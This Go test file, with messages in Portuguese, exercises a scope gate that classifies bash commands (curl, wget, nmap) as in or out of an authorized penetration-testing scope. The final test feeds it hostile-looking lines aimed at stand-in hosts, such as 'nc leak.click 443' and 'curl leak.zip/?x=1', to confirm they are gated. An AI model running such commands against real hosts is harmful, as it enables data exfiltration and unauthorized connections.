package scope

import (
	"encoding/json"
	"testing"
)

func pv(cmd string) string {
	b, _ := json.Marshal(map[string]string{"command": cmd})
	return string(b)
}

func TestFresh_InScopeDownloadBlocked(t *testing.T) {
	s := Parse([]string{"target.lab", "portal.orbita.hc"})
	cmds := []string{
		`wget http://target.lab/backup.zip`,
		`curl -s http://target.lab/setup.sh`,
		`curl http://portal.orbita.hc/README.md`,
		`curl http://target.lab/manage.py`,
		`curl http://target.lab/keys/id_rsa.pub`,
		`curl http://target.lab/cgi-bin/x.pl`,
	}
	for _, c := range cmds {
		in, out := s.ClassifyTargets("bash", pv(c))
		if len(out) > 0 {
			t.Errorf("REGRESSÃO: %q -> gate BARRA (out=%v, in=%v) baixando de host em-escopo", c, out, in)
		} else {
			t.Logf("ok (sem furo): %q in=%v out=%v", c, in, out)
		}
	}
}

func TestFresh_NmapOutputBlocksScan(t *testing.T) {
	s := Parse([]string{"target.lab", "10.0.0.0/24"})
	cmds := []string{
		`nmap -oG out.gnmap target.lab`,
		`nmap -oN scan.nmap target.lab`,
		`nmap -oA scan -p- 10.0.0.5`,
		`nmap -oG web.gnmap -oN web.nmap 10.0.0.5`,
		`nmap -oN x.zip target.lab`,
	}
	for _, c := range cmds {
		in, out := s.ClassifyTargets("bash", pv(c))
		if len(out) > 0 {
			t.Errorf("REGRESSÃO: %q -> gate BARRA scan de alvo em-escopo (out=%v, in=%v)", c, out, in)
		} else {
			t.Logf("ok (sem furo): %q in=%v out=%v", c, in, out)
		}
	}
}

func TestFresh_WhichExtsBreak(t *testing.T) {
	s := Parse([]string{"t.lab"})
	exts := []string{"zip", "sh", "md", "pl", "py", "pub", "sql", "txt", "json", "xml", "gnmap", "nmap", "bak", "db", "tar", "gz",
		"xlsx", "docx", "pptx", "odt", "webm", "woff", "bmp", "apk", "iso", "deb", "rpm", "jsonl"}
	for _, e := range exts {
		c := "curl http://t.lab/file." + e
		_, out := s.ClassifyTargets("bash", pv(c))
		t.Logf("ext .%-6s -> out=%v  (barra? %v)", e, out, len(out) > 0)
	}
}

func TestFresh_BareHostStillGated(t *testing.T) {
	s := Parse([]string{"10.0.0.5"})
	for _, c := range []string{`curl leak.zip/?x=1`, `wget evil.ninja`, `nc leak.click 443`} {
		_, out := s.ClassifyTargets("bash", pv(c))
		if len(out) == 0 {
			t.Errorf("ESCAPE inesperado: %q não foi gateado (out vazio)", c)
		} else {
			t.Logf("gateado ok: %q out=%v", c, out)
		}
	}
}
